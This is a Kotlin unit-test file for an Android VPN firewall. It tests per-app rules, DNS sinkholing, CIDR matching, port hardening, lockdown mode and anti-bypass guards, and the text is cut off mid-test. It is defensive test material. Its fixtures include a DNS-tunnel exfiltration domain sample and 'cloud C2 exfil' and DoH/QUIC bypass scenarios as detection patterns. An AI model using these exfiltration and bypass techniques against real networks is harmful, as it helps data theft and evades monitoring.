package com.example

import com.example.data.local.AppRuleEntity
import com.example.data.local.DnsBlocklistEntity
import com.example.data.local.EndpointRuleEntity
import com.example.data.model.ActiveNetworkState
import com.example.data.model.ActiveTransport
import com.example.data.model.AppRowLayoutMode
import com.example.data.model.AppThemeOption
import com.example.data.model.BlocklistCategory
import com.example.data.model.CellularGen
import com.example.data.model.CleanerCategory
import com.example.data.model.DeviceHealthSnapshot
import com.example.data.model.DohProvider
import com.example.data.model.EndpointAction
import com.example.data.model.FirewallPreferences
import com.example.data.model.PacketDecision
import com.example.data.model.RamTelemetry
import com.example.data.model.SimSlot
import com.example.data.model.StorageOverview
import com.example.isolation.IsolationBoxRuntime
import com.example.tools.SafeStorageCleanerEngine
import com.example.ui.components.isBlockedSandboxHost
import com.example.vpn.NearbyProtocolType
import com.example.vpn.PacketInspector
import com.example.vpn.ParsedPacket
import com.example.vpn.RuleEvaluator
import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertNotNull
import org.junit.Assert.assertTrue
import org.junit.Test

class ExampleUnitTest {

    @Test
    fun ruleEvaluator_enforcesSimSlot_radioGeneration_bgTrackers_nearby_and_ddos() {
        val evaluator = RuleEvaluator()
        val rule = AppRuleEntity(
            packageName = "com.test.social",
            uid = 10200,
            appName = "Test Social",
            isSystemApp = false,
            allowWifi = true,
            allowSim1 = true,
            allowSim2 = false,
            allow2G = false,
            allow5G = true,
            allowBackground = true,
            blockBackgroundTrackers = true,
            blockForegroundTrackers = false
        )
        val prefs = FirewallPreferences(
            blockBackgroundTrackersGlobal = true,
            blockForegroundTrackersGlobal = false,
            blockNearbyLanGlobal = true,
            blockMdns = true,
            ddosProtectionEnabled = true,
            ddosPpsThreshold = 5
        )

        // 1. SIM 2 blocked while SIM 1 allowed
        val sim2Net = ActiveNetworkState(
            transport = ActiveTransport.CELLULAR,
            cellularGen = CellularGen.GEN_5G,
            simSlot = SimSlot.SIM_2,
            isScreenOn = true,
            foregroundPackage = "com.test.social"
        )
        val (blockedSim2, reasonSim2) = evaluator.evaluateAppBlockedForCurrentNetwork(rule, prefs, sim2Net)
        assertTrue(blockedSim2)
        assertTrue(reasonSim2.contains("SIM 2"))

        // 2. 2G blocked on SIM 1
        val sim12g = sim2Net.copy(simSlot = SimSlot.SIM_1, cellularGen = CellularGen.GEN_2G)
        val (blocked2g, reason2g) = evaluator.evaluateAppBlockedForCurrentNetwork(rule, prefs, sim12g)
        assertTrue(blocked2g)
        assertTrue(reason2g.contains("2G"))

        // 3. Background tracker blocked while app is not in foreground
        val wifiBgNet = ActiveNetworkState(
            transport = ActiveTransport.WIFI,
            isScreenOn = true,
            foregroundPackage = "com.other.browser"
        )
        val trackerPacket = ParsedPacket(
            ipVersion = 4,
            protocolNumber = 17,
            protocolName = "DNS",
            sourceIp = "10.215.173.1",
            destIp = "10.215.173.2",
            sourcePort = 51234,
            destPort = 53,
            headerLength = 20,
            payloadOffset = 28,
            payloadLength = 32,
            totalLength = 60,
            dnsQueryDomain = "events.appsflyer.com"
        )
        val bgEval = evaluator.evaluatePacket(
            uid = 10200,
            rule = rule,
            packet = trackerPacket,
            prefs = prefs,
            net = wifiBgNet,
            endpoints = emptyList(),
            dnsBlocklist = listOf(
                DnsBlocklistEntity("events.appsflyer.com", BlocklistCategory.TRACKERS.name)
            )
        )
        assertEquals(PacketDecision.BG_TRACKER_BLOCKED, bgEval.decision)

        // 4. Nearby mDNS probe dropped when Nearby Guard is enabled
        val mdnsPacket = trackerPacket.copy(
            destIp = "224.0.0.251",
            destPort = 5353,
            dnsQueryDomain = "_googlecast._tcp.local",
            nearbyType = NearbyProtocolType.MDNS
        )
        val nearbyEval = evaluator.evaluatePacket(
            uid = 10200,
            rule = rule,
            packet = mdnsPacket,
            prefs = prefs,
            net = wifiBgNet,
            endpoints = emptyList(),
            dnsBlocklist = emptyList()
        )
        assertEquals(PacketDecision.NEARBY_BLOCKED, nearbyEval.decision)

        // 5. DDoS rate limiter triggers when PPS threshold exceeded
        val benignPacket = trackerPacket.copy(dnsQueryDomain = "example.org")
        var lastDecision = PacketDecision.ALLOWED
        val now = System.currentTimeMillis()
        repeat(7) {
            lastDecision = evaluator.evaluatePacket(
                uid = 10999,
                rule = rule.copy(uid = 10999, packageName = "com.burst.app"),
                packet = benignPacket,
                prefs = prefs,
                net = wifiBgNet,
                endpoints = emptyList(),
                dnsBlocklist = emptyList(),
                nowMs = now
            ).decision
        }
        assertEquals(PacketDecision.RATE_LIMITED, lastDecision)
    }

    @Test
    fun packetInspector_buildsValidDnsSinkholePacket() {
        // Minimal IPv4 + UDP DNS query packet (20 IP + 8 UDP + 12 DNS header)
        val req = ByteArray(40)
        req[0] = 0x45.toByte()
        req[3] = 40
        req[9] = 17 // UDP
        req[12] = 10; req[13] = 215.toByte(); req[14] = 173.toByte(); req[15] = 1
        req[16] = 10; req[17] = 215.toByte(); req[18] = 173.toByte(); req[19] = 2
        req[20] = 0xC3.toByte(); req[21] = 0x50.toByte() // src port 50000
        req[22] = 0; req[23] = 53 // dst port 53
        req[24] = 0; req[25] = 20 // udp len

        val parsed = PacketInspector.parse(req, req.size)
        assertNotNull(parsed)
        assertEquals("DNS", parsed!!.protocolName)
        val sinkhole = PacketInspector.buildIpv4DnsSinkholeResponse(req, parsed)
        assertNotNull(sinkhole)
        assertEquals(40, sinkhole!!.size)
        // Verify RCODE = 3 (NXDOMAIN)
        assertEquals(0x83.toByte(), sinkhole[31])
    }

    @Test
    fun packetInspector_buildsValidIpv6DnsSinkhole_andMatchesCidr() {
        // Minimal IPv6 (40 bytes) + UDP (8 bytes) + DNS header (12 bytes) = 60 bytes
        val req = ByteArray(60)
        req[0] = 0x60.toByte() // Version 6
        req[4] = 0; req[5] = 20 // Payload length = 20 (8 UDP + 12 DNS)
        req[6] = 17 // Next Header = UDP
        req[7] = 64 // Hop limit
        // Src IP: fd00:fvp::1
        req[8] = 0xfd.toByte(); req[23] = 1
        // Dst IP: fd00:fvp::2
        req[24] = 0xfd.toByte(); req[39] = 2
        // UDP src port 51000, dst port 53, length 20
        req[40] = 0xC7.toByte(); req[41] = 0x38.toByte()
        req[42] = 0; req[43] = 53
        req[44] = 0; req[45] = 20

        val parsed = PacketInspector.parse(req, req.size)
        assertNotNull(parsed)
        assertEquals(6, parsed!!.ipVersion)
        assertEquals("DNS6", parsed.protocolName)

        val sinkhole = PacketInspector.buildDnsSinkholeResponse(req, parsed)
        assertNotNull(sinkhole)
        assertEquals(60, sinkhole!!.size)
        // Verify RCODE = 3 (NXDOMAIN) at offset 40 + 8 + 3 = 51
        assertEquals(0x83.toByte(), sinkhole[51])
        // Verify UDP checksum (bytes 46..47) is non-zero (mandatory per RFC 2460)
        val checksum = ((sinkhole[46].toInt() and 0xFF) shl 8) or (sinkhole[47].toInt() and 0xFF)
        assertTrue(checksum != 0)

        // CIDR matching checks
        assertTrue(PacketInspector.matchesIpOrCidr("185.220.101.42", "185.220.101.0/24"))
        assertTrue(!PacketInspector.matchesIpOrCidr("185.220.102.1", "185.220.101.0/24"))
        assertTrue(PacketInspector.matchesIpOrCidr("10.20.30.40", "10.0.0.0/8"))
    }

    @Test
    fun ruleEvaluator_enforcesProtocolHardening_cidrBlocks_and_securityScore() {
        val evaluator = RuleEvaluator()
        val rule = AppRuleEntity(
            packageName = "com.example.browser",
            uid = 10300,
            appName = "Browser",
            isSystemApp = false
        )
        val wifiNet = ActiveNetworkState(
            transport = ActiveTransport.WIFI,
            isScreenOn = true,
            foregroundPackage = "com.example.browser"
        )
        val prefs = FirewallPreferences(
            blockPlaintextHttp = true,
            blockDnsBypassPorts = true,
            blockDangerousPorts = true
        )

        // 1. Cleartext HTTP (port 80) blocked when blockPlaintextHttp = true
        val httpPacket = ParsedPacket(
            ipVersion = 4, protocolNumber = 6, protocolName = "TCP",
            sourceIp = "10.215.173.1", destIp = "93.184.216.34",
            sourcePort = 44321, destPort = 80,
            headerLength = 20, payloadOffset = 40, payloadLength = 20, totalLength = 60
        )
        val httpEval = evaluator.evaluatePacket(
            uid = 10300, rule = rule, packet = httpPacket, prefs = prefs,
            net = wifiNet, endpoints = emptyList(), dnsBlocklist = emptyList()
        )
        assertEquals(PacketDecision.PORT_HARDENING_BLOCKED, httpEval.decision)

        // 2. External DoT bypass (port 853) blocked
        val dotPacket = httpPacket.copy(destPort = 853)
        val dotEval = evaluator.evaluatePacket(
            uid = 10300, rule = rule, packet = dotPacket, prefs = prefs,
            net = wifiNet, endpoints = emptyList(), dnsBlocklist = emptyList()
        )
        assertEquals(PacketDecision.PORT_HARDENING_BLOCKED, dotEval.decision)

        // 3. Dangerous SMB port 445 blocked
        val smbPacket = httpPacket.copy(destPort = 445)
        val smbEval = evaluator.evaluatePacket(
            uid = 10300, rule = rule, packet = smbPacket, prefs = prefs,
            net = wifiNet, endpoints = emptyList(), dnsBlocklist = emptyList()
        )
        assertEquals(PacketDecision.PORT_HARDENING_BLOCKED, smbEval.decision)

        // 4. CIDR blocklist rule drops matching IP on HTTPS 443
        val httpsPacket = httpPacket.copy(destIp = "185.220.101.77", destPort = 443)
        val cidrEval = evaluator.evaluatePacket(
            uid = 10300, rule = rule, packet = httpsPacket, prefs = prefs,
            net = wifiNet, endpoints = emptyList(),
            dnsBlocklist = listOf(DnsBlocklistEntity("185.220.101.0/24", BlocklistCategory.CUSTOM.name))
        )
        assertEquals(PacketDecision.SINKHOLED, cidrEval.decision)

        // 5. Security score reflects armed vs paused + unsecured Wi-Fi penalty
        val armedScore = prefs.computeSecurityScore(isVpnRunning = true, isWifiUnsecured = false)
        val pausedScore = prefs.computeSecurityScore(isVpnRunning = false, isWifiUnsecured = true)
        assertTrue(armedScore > pausedScore)
        assertTrue(armedScore in 80..100)
    }

    @Test
    fun ruleEvaluator_enforcesNetGuardApplyRules_lockdownWhitelist_and_reversePtrEndpointLocking() {
        val evaluator = RuleEvaluator()
        val wifiNet = ActiveNetworkState(
            transport = ActiveTransport.WIFI,
            isScreenOn = true,
            foregroundPackage = "com.test.messenger"
        )
        val httpsPacket = ParsedPacket(
            ipVersion = 4, protocolNumber = 6, protocolName = "TCP",
            sourceIp = "10.215.173.1", destIp = "142.250.190.14",
            sourcePort = 51000, destPort = 443,
            headerLength = 20, payloadOffset = 40, payloadLength = 20, totalLength = 60
        )

        // 1. NetGuard applyRules = false bypasses Wi-Fi block when Lockdown is OFF
        val bypassedRule = AppRuleEntity(
            packageName = "com.test.messenger",
            uid = 10400,
            appName = "Messenger",
            isSystemApp = false,
            applyRules = false,
            allowWifi = false,
            bypassLockdown = false
        )
        val normalPrefs = FirewallPreferences(isLockdownMode = false)
        val bypassEval = evaluator.evaluatePacket(
            uid = 10400,
            rule = bypassedRule,
            packet = httpsPacket,
            prefs = normalPrefs,
            net = wifiNet,
            endpoints = emptyList(),
            dnsBlocklist = emptyList()
        )
        assertEquals(PacketDecision.ALLOWED, bypassEval.decision)

        // 2. Lockdown Mode STILL blocks applyRules = false unless bypassLockdown = true
        val lockdownPrefs = FirewallPreferences(isLockdownMode = true)
        val lockedEval = evaluator.evaluatePacket(
            uid = 10400,
            rule = bypassedRule,
            packet = httpsPacket,
            prefs = lockdownPrefs,
            net = wifiNet,
            endpoints = emptyList(),
            dnsBlocklist = emptyList()
        )
        assertEquals(PacketDecision.LOCKDOWN_BLOCKED, lockedEval.decision)

        // 3. Adding app to Lockdown Mode (bypassLockdown = true) permits traffic during Lockdown
        val lockdownWhitelisted = bypassedRule.copy(applyRules = true, allowWifi = true, bypassLockdown = true)
        val allowedInLockdown = evaluator.evaluatePacket(
            uid = 10400,
            rule = lockdownWhitelisted,
            packet = httpsPacket,
            prefs = lockdownPrefs,
            net = wifiNet,
            endpoints = emptyList(),
            dnsBlocklist = emptyList()
        )
        assertEquals(PacketDecision.ALLOWED, allowedInLockdown.decision)

        // 4. Per-app connection lock matches reverse-resolved PTR hostname AND port-specific rules
        val strictRule = AppRuleEntity(
            packageName = "com.test.messenger",
            uid = 10400,
            appName = "Messenger",
            isSystemApp = false
        )
        val ptrBlockRule = EndpointRuleEntity(
            id = 1L,
            packageName = "com.test.messenger",
            hostOrIp = "1e100.net",
            port = 443,
            action = EndpointAction.BLOCK.name
        )
        val ptrEval = evaluator.evaluatePacket(
            uid = 10400,
            rule = strictRule,
            packet = httpsPacket,
            prefs = normalPrefs,
            net = wifiNet,
            endpoints = listOf(ptrBlockRule),
            dnsBlocklist = emptyList(),
            reversePtrHost = "lga34s32-in-f14.1e100.net"
        )
        assertEquals(PacketDecision.BLOCKED, ptrEval.decision)
    }

    @Test
    fun packetInspector_extractsBothIpv4A_and_Ipv6AAAA_dnsAnswers() {
        // Construct a minimal DNS response with 1 question ("a.co") and 2 answers:
        // Answer 1: A record -> 93.184.216.34
        // Answer 2: AAAA record -> 2606:2800:0220:0001:0248:1893:25c8:1946
        val dns = mutableListOf<Byte>()
        // Header (12 bytes): ID=0x1234, Flags=0x8180, QDCOUNT=1, ANCOUNT=2, NSCOUNT=0, ARCOUNT=0
        dns.addAll(listOf(0x12, 0x34, 0x81, 0x80, 0x00, 0x01, 0x00, 0x02, 0x00, 0x00, 0x00, 0x00).map { it.toByte() })
        // Question: 1 'a' 2 'c' 'o' 0, QTYPE=A(1), QCLASS=IN(1)
        dns.addAll(listOf(1, 'a'.code, 2, 'c'.code, 'o'.code, 0, 0, 1, 0, 1).map { it.toByte() })
        // Answer 1 (A): Pointer 0xC00C, TYPE=1, CLASS=1, TTL=60, RDLENGTH=4, IP=93.184.216.34
        dns.addAll(listOf(0xC0, 0x0C, 0x00, 0x01, 0x00, 0x01, 0x00, 0x00, 0x00, 0x3C, 0x00, 0x04, 93, 184, 216, 34).map { it.toByte() })
        // Answer 2 (AAAA): Pointer 0xC00C, TYPE=28, CLASS=1, TTL=60, RDLENGTH=16, IP=2606:2800:220:1:248:1893:25c8:1946
        dns.addAll(
            listOf(
                0xC0, 0x0C, 0x00, 0x1C, 0x00, 0x01, 0x00, 0x00, 0x00, 0x3C, 0x00, 0x10,
                0x26, 0x06, 0x28, 0x00, 0x02, 0x20, 0x00, 0x01,
                0x02, 0x48, 0x18, 0x93, 0x25, 0xC8, 0x19, 0x46
            ).map { it.toByte() }
        )

        val ips = PacketInspector.extractDnsAnswerIps(dns.toByteArray())
        assertEquals(2, ips.size)
        assertTrue(ips.contains("93.184.216.34"))
        assertTrue(ips.any { it.startsWith("2606:2800:") })
    }

    @Test
    fun bugFixRegressions_dnsQtype_ipv6Cidr_captivePortalHttp80_and_exactPortPrecedence() {
        // 1. DNS QTYPE differentiates A (1) vs AAAA (28) queries of identical length/domain
        val queryA = byteArrayOf(
            0x12, 0x34, 0x01, 0x00, 0x00, 0x01, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
            0x07, 'e'.code.toByte(), 'x'.code.toByte(), 'a'.code.toByte(), 'm'.code.toByte(),
            'p'.code.toByte(), 'l'.code.toByte(), 'e'.code.toByte(),
            0x03, 'c'.code.toByte(), 'o'.code.toByte(), 'm'.code.toByte(),
            0x00, 0x00, 0x01, 0x00, 0x01
        )
        val queryAAAA = queryA.copyOf().also { it[it.size - 3] = 28 }
        assertEquals(queryA.size, queryAAAA.size)
        assertEquals(1, PacketInspector.extractDnsQtype(queryA))
        assertEquals(28, PacketInspector.extractDnsQtype(queryAAAA))

        // 2. IPv6 CIDR matching, normalized IPv6 equality, and route parsing
        assertTrue(PacketInspector.matchesIpOrCidr("2606:4700:4700::1111", "2606:4700::/32"))
        assertTrue(!PacketInspector.matchesIpOrCidr("2606:4701::1", "2606:4700::/32"))
        assertTrue(PacketInspector.matchesIpOrCidr("2001:0db8:0000:0000:0000:0000:0000:0001", "2001:db8::1"))
        assertTrue(!PacketInspector.matchesIpOrCidr("93.184.216.34", "analytics.google.com"))
        assertTrue(PacketInspector.isValidIpCidr("2606:4700::/32"))
        assertNotNull(PacketInspector.parseIpRoute("fd00:10:215:173::1"))
        assertNotNull(PacketInspector.parseIpRoute("fd00:10:215:173::2"))

        // 3. Captive portal bypass permits cleartext HTTP port 80 sign-in even when blockPlaintextHttp is enabled
        val evaluator = RuleEvaluator()
        val appRule = AppRuleEntity(
            packageName = "com.example.browser",
            uid = 10500,
            appName = "Browser",
            isSystemApp = false
        )
        val captiveNet = ActiveNetworkState(
            transport = ActiveTransport.WIFI,
            isCaptivePortal = true,
            isScreenOn = true,
            foregroundPackage = "com.example.browser"
        )
        val http80Packet = ParsedPacket(
            ipVersion = 4, protocolNumber = 6, protocolName = "TCP",
            sourceIp = "10.215.173.1", destIp = "93.184.216.34",
            sourcePort = 52000, destPort = 80,
            headerLength = 20, payloadOffset = 40, payloadLength = 20, totalLength = 60
        )
        val captiveBypassPrefs = FirewallPreferences(
            blockPlaintextHttp = true,
            captivePortalBypass = true
        )
        val captiveEval = evaluator.evaluatePacket(
            uid = 10500, rule = appRule, packet = http80Packet,
            prefs = captiveBypassPrefs, net = captiveNet,
            endpoints = emptyList(), dnsBlocklist = emptyList()
        )
        assertEquals(PacketDecision.ALLOWED, captiveEval.decision)

        // 4. Exact-port endpoint rule takes precedence over older wildcard port-0 rule
        val normalWifi = captiveNet.copy(isCaptivePortal = false)
        val httpsPacket = http80Packet.copy(destPort = 443)
        val wildcardBlock = EndpointRuleEntity(
            id = 1L, packageName = "com.example.browser", hostOrIp = "93.184.216.34",
            port = 0, action = EndpointAction.BLOCK.name, createdAtMs = 1000L
        )
        val exactPortAllow = EndpointRuleEntity(
            id = 2L, packageName = "com.example.browser", hostOrIp = "93.184.216.34",
            port = 443, action = EndpointAction.ALLOW.name, createdAtMs = 2000L
        )
        val precedenceEval = evaluator.evaluatePacket(
            uid = 10500, rule = appRule, packet = httpsPacket,
            prefs = FirewallPreferences(), net = normalWifi,
            endpoints = listOf(wildcardBlock, exactPortAllow), dnsBlocklist = emptyList()
        )
        assertEquals(PacketDecision.ALLOWED, precedenceEval.decision)
    }

    @Test
    fun dnsTunnelDetector_flagsHighEntropyExfil_skipsCdns_andHonorsAllowExceptions() {
        val exfilDomain = "a9f4c82d1b7e630f92a5e8c417b2d6f0a3c9e184b5d7f2a6.exfil.evil.test"
        val normalDomain = "api.github.com"
        val longCdnDomain = "d1a2b3c4e5f6g7h8i9j0k1l2m3n4o5p6q7r8s9t0.cloudfront.net"

        assertTrue(PacketInspector.isSuspiciousDnsTunnel(exfilDomain))
        assertTrue(!PacketInspector.isSuspiciousDnsTunnel(normalDomain))
        assertTrue(!PacketInspector.isSuspiciousDnsTunnel(longCdnDomain))

        val evaluator = RuleEvaluator()
        val rule = AppRuleEntity(
            packageName = "com.test.agent",
            uid = 10600,
            appName = "Test Agent",
            isSystemApp = false
        )
        val wifiNet = ActiveNetworkState(
            transport = ActiveTransport.WIFI,
            isScreenOn = true,
            foregroundPackage = "com.test.agent"
        )
        val tunnelPacket = ParsedPacket(
            ipVersion = 4, protocolNumber = 17, protocolName = "DNS",
            sourceIp = "10.215.173.1", destIp = "10.215.173.2",
            sourcePort = 54321, destPort = 53,
            headerLength = 20, payloadOffset = 28, payloadLength = 80, totalLength = 108,
            dnsQueryDomain = exfilDomain
        )

        val blockedEval = evaluator.evaluatePacket(
            uid = 10600, rule = rule, packet = tunnelPacket,
            prefs = FirewallPreferences(ddosProtectionEnabled = true),
            net = wifiNet, endpoints = emptyList(), dnsBlocklist = emptyList()
        )
        assertEquals(PacketDecision.SINKHOLED, blockedEval.decision)
        assertEquals("DNS_TUNNEL", blockedEval.threatCategory)

        // Explicit allowlist exception overrides heuristic DNS tunnel detector
        val allowedEval = evaluator.evaluatePacket(
            uid = 10600, rule = rule, packet = tunnelPacket,
            prefs = FirewallPreferences(ddosProtectionEnabled = true),
            net = wifiNet, endpoints = emptyList(),
            dnsBlocklist = listOf(
                DnsBlocklistEntity(
                    domain = "exfil.evil.test",
                    category = BlocklistCategory.CUSTOM.name,
                    isAllowException = true,
                    isEnabled = true
                )
            )
        )
        assertEquals(PacketDecision.ALLOWED, allowedEval.decision)
    }

    @Test
    fun antiBypassDefenses_blockQuic_dohCanary_publicResolvers_stun_and_unauthorizedCloudC2() {
        val evaluator = RuleEvaluator()
        val sketchyApp = AppRuleEntity(
            packageName = "com.sketchy.flashlight",
            uid = 10700,
            appName = "Flashlight",
            isSystemApp = false
        )
        val telegramApp = AppRuleEntity(
            packageName = "org.telegram.messenger",
            uid = 10701,
            appName = "Telegram",
            isSystemApp = false
        )
        val wifiNet = ActiveNetworkState(
            transport = ActiveTransport.WIFI,
            isScreenOn = true,
            foregroundPackage = "com.sketchy.flashlight"
        )
        val prefs = FirewallPreferences(
            blockQuicUdp443 = true,
            blockDohCanaryAndResolvers = true,
            blockStunWebRtcLeaks = true,
            blockCloudC2Abuse = true
        )

        // 1. QUIC / HTTP3 (UDP 443) blocked to force inspectable TCP fallback
        val quicPacket = ParsedPacket(
            ipVersion = 4, protocolNumber = 17, protocolName = "UDP",
            sourceIp = "10.215.173.1", destIp = "142.250.190.14",
            sourcePort = 51000, destPort = 443,
            headerLength = 20, payloadOffset = 28, payloadLength = 120, totalLength = 148
        )
        val quicEval = evaluator.evaluatePacket(
            uid = 10700, rule = sketchyApp, packet = quicPacket,
            prefs = prefs, net = wifiNet, endpoints = emptyList(), dnsBlocklist = emptyList()
        )
        assertEquals(PacketDecision.PORT_HARDENING_BLOCKED, quicEval.decision)
        assertEquals("QUIC_BYPASS", quicEval.threatCategory)

        // 2. DoH Canary domain (use-application-dns.net) sinkholed
        val canaryPacket = quicPacket.copy(
            destIp = "10.215.173.2", destPort = 53, protocolName = "DNS",
            dnsQueryDomain = "use-application-dns.net"
        )
        val canaryEval = evaluator.evaluatePacket(
            uid = 10700, rule = sketchyApp, packet = canaryPacket,
            prefs = prefs, net = wifiNet, endpoints = emptyList(), dnsBlocklist = emptyList()
        )
        assertEquals(PacketDecision.SINKHOLED, canaryEval.decision)

        // 3. Hardcoded public DoH resolver bypass (8.8.8.8:443 TCP) blocked
        val hardcodedDohPacket = ParsedPacket(
            ipVersion = 4, protocolNumber = 6, protocolName = "TCP",
            sourceIp = "10.215.173.1", destIp = "8.8.8.8",
            sourcePort = 52000, destPort = 443,
            headerLength = 20, payloadOffset = 40, payloadLength = 60, totalLength = 100,
            tlsSniDomain = "dns.google"
        )
        val dohBypassEval = evaluator.evaluatePacket(
            uid = 10700, rule = sketchyApp, packet = hardcodedDohPacket,
            prefs = prefs, net = wifiNet, endpoints = emptyList(), dnsBlocklist = emptyList()
        )
        assertEquals(PacketDecision.PORT_HARDENING_BLOCKED, dohBypassEval.decision)
        assertEquals("DOH_BYPASS", dohBypassEval.threatCategory)

        // 4. STUN / WebRTC UDP 19302 leak blocked
        val stunPacket = quicPacket.copy(destIp = "74.125.250.129", destPort = 19302)
        val stunEval = evaluator.evaluatePacket(
            uid = 10700, rule = sketchyApp, packet = stunPacket,
            prefs = prefs, net = wifiNet, endpoints = emptyList(), dnsBlocklist = emptyList()
        )
        assertEquals(PacketDecision.PORT_HARDENING_BLOCKED, stunEval.decision)
        assertEquals("STUN_WEBRTC_LEAK", stunEval.threatCategory)

        // 5. Living-off-the-Cloud C2: Flashlight contacting api.telegram.org is BLOCKED as CLOUD_C2_EXFIL,
        //    while official org.telegram.messenger is ALLOWED!
        val telegramApiPacket = hardcodedDohPacket.copy(
            destIp = "149.154.167.220",
            tlsSniDomain = "api.telegram.org"
        )
        val spywareEval = evaluator.evaluatePacket(
            uid = 10700, rule = sketchyApp, packet = telegramApiPacket,
            prefs = prefs, net = wifiNet, endpoints = emptyList(), dnsBlocklist = emptyList()
        )
        assertEquals(PacketDecision.SINKHOLED, spywareEval.decision)
        assertEquals("CLOUD_C2_EXFIL", spywareEval.threatCategory)

        val officialTelegramEval = evaluator.evaluatePacket(
            uid = 10701, rule = telegramApp, packet = telegramApiPacket,
            prefs = prefs, net = wifiNet.copy(foregroundPackage = "org.telegram.messenger"),
            endpoints = emptyList(), dnsBlocklist = emptyList()
        )
        assertEquals(PacketDecision.ALLOWED, officialTelegramEval.decision)
    }

    @Test
    fun regression_edns0Stripping_explicitAllowOverride_andIpv6UlaClassification() {
        // 1. EDNS0 OPT additional record (11 trailing bytes, ARCOUNT=1) is stripped cleanly in DNS sinkhole
        val dnsPayload = byteArrayOf(
            0x12, 0x34, 0x01, 0x00, // TxID=0x1234, standard query
            0x00, 0x01, 0x00, 0x00, // QDCOUNT=1, ANCOUNT=0
            0x00, 0x00, 0x00, 0x01, // NSCOUNT=0, ARCOUNT=1 (EDNS0 OPT)
            0x03, 'a'.code.toByte(), 'd'.code.toByte(), 's'.code.toByte(),
            0x04, 't'.code.toByte(), 'e'.code.toByte(), 's'.code.toByte(), 't'.code.toByte(),
            0x00, 0x00, 0x01, 0x00, 0x01, // ads.test IN A (14 bytes -> question ends at offset 26)
            // Trailing EDNS0 OPT pseudo-RR (11 bytes)
            0x00, 0x00, 0x29, 0x04, 0xD0.toByte(), 0x00, 0x00, 0x00, 0x00, 0x00, 0x00
        )
        val totalLen = 20 + 8 + dnsPayload.size
        val ipv4Req = ByteArray(totalLen)
        ipv4Req[0] = 0x45
        ipv4Req[2] = ((totalLen ushr 8) and 0xFF).toByte()
        ipv4Req[3] = (totalLen and 0xFF).toByte()
        ipv4Req[8] = 64
        ipv4Req[9] = 17 // UDP
        // src 10.215.173.1 -> dst 10.215.173.2
        ipv4Req[12] = 10; ipv4Req[13] = 215.toByte(); ipv4Req[14] = 173.toByte(); ipv4Req[15] = 1
        ipv4Req[16] = 10; ipv4Req[17] = 215.toByte(); ipv4Req[18] = 173.toByte(); ipv4Req[19] = 2
        val udpLen = 8 + dnsPayload.size
        ipv4Req[20] = 0xC0.toByte(); ipv4Req[21] = 0x01 // srcPort 49153
        ipv4Req[22] = 0x00; ipv4Req[23] = 0x35 // dstPort 53
        ipv4Req[24] = ((udpLen ushr 8) and 0xFF).toByte()
        ipv4Req[25] = (udpLen and 0xFF).toByte()
        System.arraycopy(dnsPayload, 0, ipv4Req, 28, dnsPayload.size)

        val parsedReq = PacketInspector.parse(ipv4Req, ipv4Req.size)
        assertNotNull(parsedReq)
        val sinkholePkt = PacketInspector.buildDnsSinkholeResponse(ipv4Req, parsedReq!!)
        assertNotNull(sinkholePkt)
        // IP(20) + UDP(8) + DNS header(12) + Question(14) = 54 bytes (11-byte EDNS0 OPT removed!)
        assertEquals(20 + 8 + 26, sinkholePkt!!.size)
        // ARCOUNT must be 0 and RCODE must be NXDOMAIN (3)
        assertEquals(0, sinkholePkt[28 + 10].toInt() and 0xFF)
        assertEquals(0, sinkholePkt[28 + 11].toInt() and 0xFF)
        assertEquals(0x03, sinkholePkt[28 + 3].toInt() and 0x0F)

        // 2. Explicit per-app EndpointAction.ALLOW overrides QUIC and Cloud C2 anti-bypass guards
        val evaluator = RuleEvaluator()
        val appRule = AppRuleEntity(
            packageName = "com.custom.botclient",
            uid = 10910,
            appName = "Custom Bot Client",
            isSystemApp = false,
            allowWifi = true
        )
        val prefs = FirewallPreferences(
            blockQuicUdp443 = true,
            blockCloudC2Abuse = true
        )
        val wifiNet = ActiveNetworkState(
            transport = ActiveTransport.WIFI,
            foregroundPackage = "com.custom.botclient"
        )
        val quicPkt = ParsedPacket(
            ipVersion = 4, protocolNumber = 17, protocolName = "UDP",
            sourceIp = "10.215.173.1", destIp = "172.217.14.206",
            sourcePort = 51000, destPort = 443,
            headerLength = 20, payloadOffset = 28, payloadLength = 1200, totalLength = 1228
        )
        val allowQuicRule = EndpointRuleEntity(
            packageName = "com.custom.botclient",
            hostOrIp = "172.217.14.206",
            port = 443,
            action = EndpointAction.ALLOW.name
        )
        val quicAllowed = evaluator.evaluatePacket(
            uid = 10910, rule = appRule, packet = quicPkt,
            prefs = prefs, net = wifiNet, endpoints = listOf(allowQuicRule), dnsBlocklist = emptyList()
        )
        assertEquals(PacketDecision.ALLOWED, quicAllowed.decision)

        val c2Pkt = ParsedPacket(
            ipVersion = 4, protocolNumber = 6, protocolName = "TCP",
            sourceIp = "10.215.173.1", destIp = "149.154.167.220",
            sourcePort = 51001, destPort = 443,
            headerLength = 20, payloadOffset = 40, payloadLength = 60, totalLength = 100,
            tlsSniDomain = "api.telegram.org"
        )
        val allowC2Rule = EndpointRuleEntity(
            packageName = "com.custom.botclient",
            hostOrIp = "api.telegram.org",
            action = EndpointAction.ALLOW.name
        )
        val c2Allowed = evaluator.evaluatePacket(
            uid = 10910, rule = appRule, packet = c2Pkt,
            prefs = prefs, net = wifiNet, endpoints = listOf(allowC2Rule), dnsBlocklist = emptyList()
        )
        assertEquals(PacketDecision.ALLOWED, c2Allowed.decision)

        // 3. IPv6 ULA (fd12::1) classified as PRIVATE_LAN while local TUN DNS (fd00:10:215:173::2) is NONE
        fun buildIpv6UdpPacket(destBytes: ByteArray, destPort: Int): ByteArray {
            val pkt = ByteArray(40 + 8)
            pkt[0] = 0x60 // IPv6
            pkt[5] = 8    // payload len = 8
            pkt[6] = 17   // UDP
            pkt[7] = 64   // hop limit
            // src = fd00:0010:0215:0173::1
            pkt[8] = 0xFD.toByte(); pkt[9] = 0x00; pkt[10] = 0x00; pkt[11] = 0x10
            pkt[12] = 0x02; pkt[13] = 0x15; pkt[14] = 0x01; pkt[15] = 0x73; pkt[23] = 0x01
            System.arraycopy(destBytes, 0, pkt, 24, 16)
            pkt[40] = 0xC0.toByte(); pkt[41] = 0x05
            pkt[42] = ((destPort ushr 8) and 0xFF).toByte()
            pkt[43] = (destPort and 0xFF).toByte()
            pkt[45] = 8
            return pkt
        }

        val ulaPeer = byteArrayOf(
            0xFD.toByte(), 0x12, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0x01
        )
        val localTunDns = byteArrayOf(
